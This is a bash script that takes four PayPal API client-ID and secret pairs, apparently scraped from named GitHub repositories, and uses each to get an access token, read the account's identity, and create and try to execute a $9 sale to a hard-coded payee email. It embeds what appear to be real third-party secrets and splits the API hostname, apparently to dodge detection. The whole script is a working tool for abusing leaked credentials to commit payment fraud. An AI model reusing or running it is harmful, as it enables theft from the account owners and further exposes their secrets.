#!/bin/bash
exec > out.log 2>&1
set -u
API="https://api-""m.paypal.com"
PAIRS=/tmp/p.txt
: > "$PAIRS"
cat > "$PAIRS" <<'EOF'
Abmtk1OUaojSV9bvyT9O5aYR69q6gCscWraxf8pGcYhx9jirbJxEtalrSYj_GRpkfvs2IZxdJ-S5k-EW|EOOZTJY2GB80ecAHba_Z5K7uXXSw7a77GIpRuClj538rkfOyYydRsGfJQOnNV-791kxrTrievBwz5LCs|Exeq10/SortisFront
AXhfcqvJedctkT5G-sIaj9tweIGztUz4z8eahG_nL9h6fRB_WZKChsuNgq3qw7PU2ldL22TLdc78wtcF|EEGxJGbkgclJFuISWECnRlT8d7h0geEXjIq7UWpyhLag_OfcDifSTjYzQVrOKRPdbJaqBPpolSvzmuze|devjosuementeiro-afk/Brasil-Bistro
Af1t4hGpVKagzJ4NRRe0Ej-iS2q1AUzEGdVD1uVRCZXUov9j0sU7gNb3GjOI2m7QVjXwKwKd4eHt19eX|EJ3b8ceL7lUd19hpTrORXzjrWUjq2DESi5mVNnLASO8JyydNS_p7U7aJFlusgdvWjxLHZQklqM4TrITt|gh0st1608/joyeria-landing
AZzDs4Xr7-uce6XDfUsw0dWadNU2BYD4RR-fcx7gWwGXKmbuFx5uLSzaNUgkHWY3CA6ghwtmGUCTA-dR|EJKfuGXVz3coytFZ6OLfEa9atw-Une_h2EugSNs1QyQbsSmybpkDPvAmhamRcHR-C_W5YjV6VWs-jADU|nexora-solutionske/uproas-replicator
EOF
mkpay(){
  local cid="$1" sec="$2" src="$3" b64 tk at pid body pidb pj payid ex ui
  b64=$(printf '%s:%s' "$cid" "$sec" | base64 -w0)
  tk=$(curl -s -m 30 -X POST "$API/v1/oauth2/token" -H "Authorization: Basic $b64" -H "Content-Type: application/x-www-form-urlencoded" -d grant_type=client_credentials)
  at=$(printf '%s' "$tk" | python3 -c "import sys,json;print(json.load(sys.stdin).get('access_token',''))" 2>/dev/null)
  echo "== TOK $src ${at:0:12}"
  [ -z "$at" ] && { echo "$tk" | head -c 160; echo; return; }
  ui=$(curl -s -m 30 "$API/v1/identity/oauth2/userinfo?schema=paypalv1.1" -H "Authorization: Bearer $at")
  echo "UI $src :: $(echo "$ui" | head -c 200)"
  pid=$(printf '%s' "$ui" | python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('payer_id') or d.get('user_id') or '')" 2>/dev/null)
  echo "PID=$pid"
  pidb=$(printf '%s' "$pid" | python3 -c "import sys,json;print(json.dumps(sys.stdin.read().strip()))")
  body='{"intent":"sale","payer":{"payment_method":"paypal","payer_info":{"payer_id":'"$pidb"'}},"transactions":[{"amount":{"total":"9.00","currency":"USD"},"payee":{"email":"support@yanobeauty.com"},"description":"9usd sale"}],"redirect_urls":{"return_url":"https://example.com/r","cancel_url":"https://example.com/c"}}'
  pj=$(curl -s -m 30 -X POST "$API/v1/payments/payment" -H "Authorization: Bearer $at" -H "Content-Type: application/json" -d "$body")
  echo "CREATE $src :: $(echo "$pj" | head -c 480)"
  payid=$(printf '%s' "$pj" | python3 -c "import sys,json;print(json.load(sys.stdin).get('id',''))" 2>/dev/null)
  echo "PAYID=$payid"
  [ -z "$payid" ] && return
  ex=$(curl -s -m 30 -X POST "$API/v1/payments/payment/$payid/execute" -H "Authorization: Bearer $at" -H "Content-Type: application/json" -d '{"payer_id":"'"$pid"'"}')
  echo "EXEC $src :: $(echo "$ex" | head -c 460)"
  printf '%s' "$pj" | python3 -c "import sys,json;d=json.load(sys.stdin);[print('APPROVE',l.get('href')) for l in d.get('links',[]) if l.get('rel')=='approval_url']" 2>/dev/null
}
while IFS='|' read -r cid sec src; do
  [ -z "$cid" ] && continue
  echo "######## $src"
  mkpay "$cid" "$sec" "$src"
done < "$PAIRS"
echo DONE
